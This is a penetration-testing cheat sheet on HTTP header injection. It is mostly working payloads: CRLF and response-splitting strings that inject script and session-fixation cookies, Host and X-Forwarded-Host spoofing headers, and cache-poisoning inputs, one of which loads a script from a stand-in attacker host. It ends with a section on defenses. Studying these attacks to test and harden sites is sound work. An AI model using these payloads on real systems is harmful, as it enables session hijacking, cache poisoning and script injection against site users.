---
title: "HTTP Header Injection Cheat Sheet: Host Headers and Payloads"
description: >-
  HTTP header injection tests for response splitting, Host header trust, redirects, cookies, cache poisoning and detection with request tools.
icon: heading
layout:
  width: default
  title:
    visible: true
  description:
    visible: true
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: true
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
  anchors:
    visible: true
---

# HTTP Header Injection

## HTTP Header Injection — Boundaries & Trust

{% hint style="info" %}
**What is HTTP Header Injection?**

HTTP header injection occurs when input alters an HTTP field value or creates additional fields. CRLF injection can split fields or responses when forbidden line breaks reach a serializer. Forwarded-header manipulation is related but distinct: it changes trusted request metadata without needing newline injection. Modern HTTP stacks often reject CR and LF before sending headers.
{% endhint %}

<details open>

<summary>CRLF Header Injection Basics</summary>

{% code title="Reflected param written into a response header (e.g. Location, Set-Cookie)" overflow="wrap" %}
```text
%0d%0aX-Injected-Header: pwned
```
{% endcode %}

{% code title="Targets that strip \r but not \n (Node http, some Java servlet containers)" overflow="wrap" %}
```text
%0aX-Injected: 1
```
{% endcode %}

{% code title="Raw byte context: JSON field, gRPC-gateway, header reflection without decode" overflow="wrap" %}
```http

X-Injected: 1
```
{% endcode %}

{% code title="Charset-normalizing back-ends that downcast multibyte chars" overflow="wrap" %}
```text
%E5%98%8A%E5%98%8D
```
{% endcode %}

{% code title="Multi-tier decode (WAF/CDN decodes once, app decodes again)" overflow="wrap" %}
```text
%25%30%64%25%30%61
```
{% endcode %}

{% code title="Header line-folding / obs-fold parsing quirks" overflow="wrap" %}
```text
%0d%0a%09X-Injected: 1
```
{% endcode %}

</details>

<details open>

<summary>HTTP Response Splitting</summary>

{% code title="Header sink + a caching proxy / pipelining client downstream" overflow="wrap" %}
```text
%0d%0aContent-Length:%200%0d%0a%0d%0aHTTP/1.1%20200%20OK%0d%0aContent-Type:%20text/html%0d%0a%0d%0a<script>alert(document.domain)</script>
```
{% endcode %}

{% code title="Header injection where Content-Type is text/html or sniffed" overflow="wrap" %}
```text
%0d%0a%0d%0a<html><body><script>alert(1)</script></body></html>
```
{% endcode %}

{% code title="Pre-auth session fixation via header sink" overflow="wrap" %}
```text
%0d%0aSet-Cookie:%20sessionid=attacker_fixed_value
```
{% endcode %}

{% code title="Redirect/302 endpoints; bypasses app-level URL allowlists" overflow="wrap" %}
```text
%0d%0aLocation:%20https://evil.example%0d%0a%0d%0a
```
{% endcode %}

{% code title="Browsers honoring the non-standard Refresh response header" overflow="wrap" %}
```text
%0d%0aRefresh:%200;url=javascript:alert(1)
```
{% endcode %}

{% code title="Loosening CSP/X-Frame-Options by injecting a duplicate header" overflow="wrap" %}
```text
%0d%0aContent-Security-Policy:%20script-src%20'unsafe-inline'%20*
```
{% endcode %}

</details>

<details open>

<summary>Host Header Attacks</summary>

{% code title="App reflects Host into emails/links without validation" overflow="wrap" %}
```http
Host: evil-attacker.com
```
{% endcode %}

{% code title="Reverse-proxy-aware frameworks that trust XFH" overflow="wrap" %}
```http
X-Forwarded-Host: evil-attacker.com
```
{% endcode %}

{% code title="Dual-header: legit Host for routing, XFH for the payload" overflow="wrap" %}
```http
Host: target.com
X-Forwarded-Host: evil.com
```
{% endcode %}

{% code title="Inconsistent URL parsing between validator and link builder" overflow="wrap" %}
```http
Host: target.com:@evil.com
```
{% endcode %}

{% code title="Fuzz the whole host-override header family" overflow="wrap" %}
```http
X-Forwarded-Host: evil.com
X-Forwarded-Port: 1337
```
{% endcode %}

{% code title="Apps with host-based trust / internal-only routing" overflow="wrap" %}
```http
Host: localhost
```
{% endcode %}

{% code title="Weak substring-based Host validation" overflow="wrap" %}
```http
Host: target.com.evil.com
```
{% endcode %}

</details>

<details open>

<summary>Cache Poisoning via Headers</summary>

{% code title="Mandatory safety step — keep impact to your own cache key" overflow="wrap" %}
```http
GET /?cb=rand123 HTTP/1.1
X-Forwarded-Host: canary.attacker.com
```
{% endcode %}

{% code title="Header reflected into body/headers but excluded from cache key" overflow="wrap" %}
```http
X-Forwarded-Host: evil.com  (unkeyed)
```
{% endcode %}

{% code title="XFH reflected unsanitized into HTML/JS" overflow="wrap" %}
```http
X-Forwarded-Host: evil.com"><script>import('//evil.com/x.js')</script>
```
{% endcode %}

{% code title="Cacheable scheme-triggered redirect" overflow="wrap" %}
```http
X-Forwarded-Scheme: http   +   X-Forwarded-Host: evil.com
```
{% endcode %}

{% code title="CRLF + unkeyed header = persistent, multi-user splitting" overflow="wrap" %}
```http
X-Forwarded-Host: evil.com%0d%0aSet-Cookie:%20poison=1
```
{% endcode %}

{% code title="Cache header limit &gt; origin limit" overflow="wrap" %}
```http
X-Metadata: AAAA...[~8KB]...AAAA
```
{% endcode %}

</details>

<details open>

<summary>Discovery, Tooling &amp; Detection</summary>

{% code title="PortSwigger Burp extension; foundational for cache poisoning" overflow="wrap" %}
```text
Param Miner (Burp): Guess headers / Guess cookies
```
{% endcode %}

{% code title="One-liner reflection + key check" overflow="wrap" %}
```bash
curl -s -D - 'https://t/' -H 'X-Forwarded-Host: probe.attacker.com' -o /dev/null
```
{% endcode %}

{% code title="Separate origin reflection from cache behavior" overflow="wrap" %}
```text
Pragma: no-cache   /   Cache-Control: no-cache
```
{% endcode %}

{% code title="Cache-state and key reconnaissance from response headers" overflow="wrap" %}
```text
Read the response: X-Cache / CF-Cache-Status / Age / Vary
```
{% endcode %}

{% code title="Confirm cross-user persistence, not mere reflection" overflow="wrap" %}
```http
Set-Cookie: foo=bar; SameSite=None; Secure  ← check it's NOT cached
```
{% endcode %}

{% code title="Bridge CRLF findings into request-smuggling/HTTP/2 downgrade" overflow="wrap" %}
```text
smuggler.py / h2csmuggler — pair CRLF testing with desync
```
{% endcode %}

</details>

<details open>

<summary>Defenses &amp; Hardening</summary>

{% code title="Primary mitigation for CRLF/response splitting" overflow="wrap" %}
```text
Strip/reject \r and \n in all header-bound user input
```
{% endcode %}

{% code title="Eliminates host-header link poisoning" overflow="wrap" %}
```text
Build absolute URLs from a server-side allowlist, never from Host
```
{% endcode %}

{% code title="Stops XFH/XFP/XFF spoofing" overflow="wrap" %}
```text
Configure trusted proxies; ignore forwarded headers from clients
```
{% endcode %}

{% code title="Prevents cache poisoning / web cache deception" overflow="wrap" %}
```text
Add unkeyed-but-reflected inputs to the cache key (or Vary)
```
{% endcode %}

{% code title="Defeats Host spoofing and routing tricks" overflow="wrap" %}
```text
Validate Host against an exact allowlist; default-deny unknown hosts
```
{% endcode %}

{% code title="Mitigates cache deception of authenticated pages" overflow="wrap" %}
```text
Set restrictive Cache-Control on authenticated/dynamic responses
```
{% endcode %}

</details>
